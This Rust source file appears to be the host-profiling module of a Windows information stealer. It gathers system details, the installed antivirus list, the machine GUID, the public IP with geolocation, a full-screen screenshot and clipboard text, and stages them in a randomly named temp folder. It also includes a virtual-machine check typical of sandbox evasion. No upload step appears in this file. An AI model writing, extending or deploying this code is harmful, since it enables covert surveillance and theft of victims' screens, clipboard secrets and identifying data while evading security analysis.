//! Host info, AV inventory, screenshot, clipboard, VM check.

use std::fs;
use std::path::Path;

use windows_sys::Win32::Foundation::HANDLE;
use windows_sys::Win32::Graphics::Gdi::{
    BitBlt, CreateCompatibleBitmap, CreateCompatibleDC, DeleteDC, DeleteObject, GetDC, GetDIBits, ReleaseDC,
    SelectObject, BITMAPINFO, BITMAPINFOHEADER, DIB_RGB_COLORS, HDC, SRCCOPY,
};
use windows_sys::Win32::System::DataExchange::{
    CloseClipboard, GetClipboardData, IsClipboardFormatAvailable, OpenClipboard,
};
use windows_sys::Win32::System::Memory::{GlobalLock, GlobalUnlock};
use windows_sys::Win32::System::Registry::{
    RegCloseKey, RegOpenKeyExW, RegQueryValueExW, HKEY, HKEY_LOCAL_MACHINE, KEY_READ,
};
use windows_sys::Win32::System::SystemInformation::{GetTickCount64, GlobalMemoryStatusEx, MEMORYSTATUSEX};
use windows_sys::Win32::UI::WindowsAndMessaging::GetSystemMetrics;

use crate::{paths, util};

const POWERSHELL: &str = "powershell.exe";

fn powershell(command: &str) -> String {
    match std::process::Command::new(POWERSHELL)
        .args(["-NoProfile", "-NonInteractive", "-Command", command])
        .output()
    {
        Ok(out) => String::from_utf8_lossy(&out.stdout).trim().to_string(),
        Err(_) => String::new(),
    }
}

fn wide(value: &str) -> Vec<u16> {
    value.encode_utf16().chain(std::iter::once(0)).collect()
}

fn reg_read(root: HKEY, path: &str, name: &str) -> Option<String> {
    let mut key: HKEY = std::ptr::null_mut();
    let path = wide(path);
    if unsafe { RegOpenKeyExW(root, path.as_ptr(), 0, KEY_READ, &mut key) } != 0 {
        return None;
    }
    let mut size = 0u32;
    let name_w = wide(name);
    let status = unsafe {
        RegQueryValueExW(key, name_w.as_ptr(), std::ptr::null(), std::ptr::null_mut(), std::ptr::null_mut(), &mut size)
    };
    if status != 0 || size == 0 {
        unsafe { RegCloseKey(key) };
        return None;
    }
    let mut buffer = vec![0u8; size as usize];
    let status = unsafe {
        RegQueryValueExW(key, name_w.as_ptr(), std::ptr::null(), std::ptr::null_mut(), buffer.as_mut_ptr(), &mut size)
    };
    unsafe { RegCloseKey(key) };
    if status != 0 {
        return None;
    }
    let utf16: Vec<u16> = buffer
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .take_while(|c| *c != 0)
        .collect();
    Some(String::from_utf16_lossy(&utf16))
}

fn ram_gb() -> String {
    let mut status: MEMORYSTATUSEX = unsafe { std::mem::zeroed() };
    status.dwLength = std::mem::size_of::<MEMORYSTATUSEX>() as u32;
    if unsafe { GlobalMemoryStatusEx(&mut status) } != 0 {
        format!("{:.1} GB", status.ullTotalPhys as f64 / 1024f64.powi(3))
    } else {
        "?".into()
    }
}

fn uptime() -> String {
    let minutes = unsafe { GetTickCount64() } / 60_000;
    format!("{}h {}m", minutes / 60, minutes % 60)
}

fn geo() -> (String, String) {
    let ip = ureq::get("https://api.ipify.org").call().ok().and_then(|r| r.into_string().ok()).unwrap_or_default();
    if ip.is_empty() {
        return ("?".into(), String::new());
    }
    let geo = ureq::get(&format!("http://ip-api.com/json/{}?fields=country,city,org", ip.trim()))
        .call()
        .ok()
        .and_then(|r| r.into_string().ok())
        .and_then(|body| serde_json::from_str::<serde_json::Value>(&body).ok());
    let mut extra = String::new();
    if let Some(value) = geo {
        for field in ["country", "city", "org"] {
            if let Some(text) = value.get(field).and_then(|v| v.as_str()) {
                extra.push_str(text);
                extra.push(' ');
            }
        }
    }
    (ip.trim().to_string(), extra.trim().to_string())
}

pub fn is_vm() -> bool {
    let markers = [
        "C:\\Windows\\System32\\drivers\\VBoxGuest.sys",
        "C:\\Windows\\System32\\drivers\\VBoxMouse.sys",
        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
        "C:\\Windows\\System32\\drivers\\vmhgfs.sys",
    ];
    if markers.iter().any(|m| Path::new(m).exists()) {
        return true;
    }
    let model = powershell("(Get-CimInstance Win32_ComputerSystem).Model").to_lowercase();
    ["virtualbox", "vmware", "virtual machine", "qemu", "xen", "kvm"].iter().any(|tag| model.contains(tag))
}

pub struct Info {
    pub host: String,
    pub user: String,
    pub fields: Vec<(String, String)>,
}

pub fn collect(out_dir: &Path) -> Info {
    let (ip, place) = geo();
    let os_name = reg_read(
        HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
        "ProductName",
    )
    .unwrap_or_else(|| "Windows".into());
    let build = reg_read(
        HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
        "CurrentBuild",
    )
    .unwrap_or_default();
    let av = powershell(
        "Get-CimInstance -Namespace root/SecurityCenter2 -Class AntiVirusProduct | Select-Object -Expand displayName",
    );
    let gpu = powershell("(Get-CimInstance Win32_VideoController).Name");
    let display = format!(
        "{}x{}",
        unsafe { GetSystemMetrics(0) },
        unsafe { GetSystemMetrics(1) }
    );

    let host = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "?".into());
    let user = std::env::var("USERNAME").unwrap_or_else(|_| "?".into());

    let fields = vec![
        ("os".into(), format!("{os_name} build {build}")),
        ("arch".into(), std::env::var("PROCESSOR_ARCHITECTURE").unwrap_or_default()),
        ("cpu".into(), std::env::var("PROCESSOR_IDENTIFIER").unwrap_or_default()),
        ("ram".into(), ram_gb()),
        ("uptime".into(), uptime()),
        ("gpu".into(), gpu),
        ("display".into(), display),
        ("av".into(), av.replace("\r\n", " | ")),
        ("ip".into(), format!("{ip} {place}")),
        ("machine_guid".into(), reg_read(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Cryptography", "MachineGuid").unwrap_or_default()),
        ("collected_at".into(), format!("{:?}", std::time::SystemTime::now())),
    ];

    let mut text = format!("host={host} user={user}\n");
    for (key, value) in &fields {
        text.push_str(&format!("{key}: {value}\n"));
    }
    let _ = fs::write(out_dir.join("system.txt"), text);

    if let Some(shot) = screenshot() {
        let _ = fs::write(out_dir.join("screenshot.bmp"), shot);
    }
    if let Some(text) = clipboard() {
        let _ = fs::write(out_dir.join("clipboard.txt"), text);
    }

    Info { host, user, fields }
}

pub fn screenshot() -> Option<Vec<u8>> {
    unsafe {
        let width = GetSystemMetrics(78);
        let height = GetSystemMetrics(79);
        if width <= 0 || height <= 0 {
            return None;
        }
        let window_dc: HDC = GetDC(std::ptr::null_mut());
        if window_dc.is_null() {
            return None;
        }
        let mem_dc = CreateCompatibleDC(window_dc);
        let bitmap = CreateCompatibleBitmap(window_dc, width, height);
        SelectObject(mem_dc, bitmap as _);
        let copied = BitBlt(mem_dc, 0, 0, width, height, window_dc, 0, 0, SRCCOPY);

        let mut info: BITMAPINFO = std::mem::zeroed();
        info.bmiHeader = BITMAPINFOHEADER {
            biSize: std::mem::size_of::<BITMAPINFOHEADER>() as u32,
            biWidth: width,
            biHeight: -height,
            biPlanes: 1,
            biBitCount: 32,
            biCompression: 0,
            ..std::mem::zeroed()
        };
        let mut pixels = vec![0u8; (width * height * 4) as usize];
        let lines = GetDIBits(
            mem_dc,
            bitmap,
            0,
            height as u32,
            pixels.as_mut_ptr() as *mut _,
            &mut info,
            DIB_RGB_COLORS,
        );
        DeleteObject(bitmap as _);
        DeleteDC(mem_dc);
        ReleaseDC(std::ptr::null_mut(), window_dc);

        if copied == 0 || lines == 0 {
            return None;
        }
        let size = 54u32 + pixels.len() as u32;
        let mut out = Vec::with_capacity(size as usize);
        out.extend_from_slice(b"BM");
        out.extend_from_slice(&size.to_le_bytes());
        out.extend_from_slice(&[0, 0, 0, 0]);
        out.extend_from_slice(&54u32.to_le_bytes());
        out.extend_from_slice(&(40u32).to_le_bytes());
        out.extend_from_slice(&width.to_le_bytes());
        out.extend_from_slice(&(-height).to_le_bytes());
        out.extend_from_slice(&1u16.to_le_bytes());
        out.extend_from_slice(&32u16.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&(pixels.len() as u32).to_le_bytes());
        out.extend_from_slice(&[0u8; 16]);
        out.extend_from_slice(&pixels);
        Some(out)
    }
}

pub fn clipboard() -> Option<String> {
    unsafe {
        if OpenClipboard(std::ptr::null_mut()) == 0 {
            return None;
        }
        // 13 == CF_UNICODETEXT
        if IsClipboardFormatAvailable(13) == 0 {
            CloseClipboard();
            return None;
        }
        let handle: HANDLE = GetClipboardData(13);
        if handle.is_null() {
            CloseClipboard();
            return None;
        }
        let pointer = GlobalLock(handle);
        if pointer.is_null() {
            CloseClipboard();
            return None;
        }
        let mut length = 0usize;
        let utf16 = pointer as *const u16;
        while *utf16.add(length) != 0 {
            length += 1;
        }
        let slice = std::slice::from_raw_parts(utf16, length);
        let text = String::from_utf16_lossy(slice);
        GlobalUnlock(handle);
        CloseClipboard();
        Some(text)
    }
}

pub fn staging_dir() -> std::path::PathBuf {
    paths::temp().join(format!("st_{}", util::random_tag()))
}
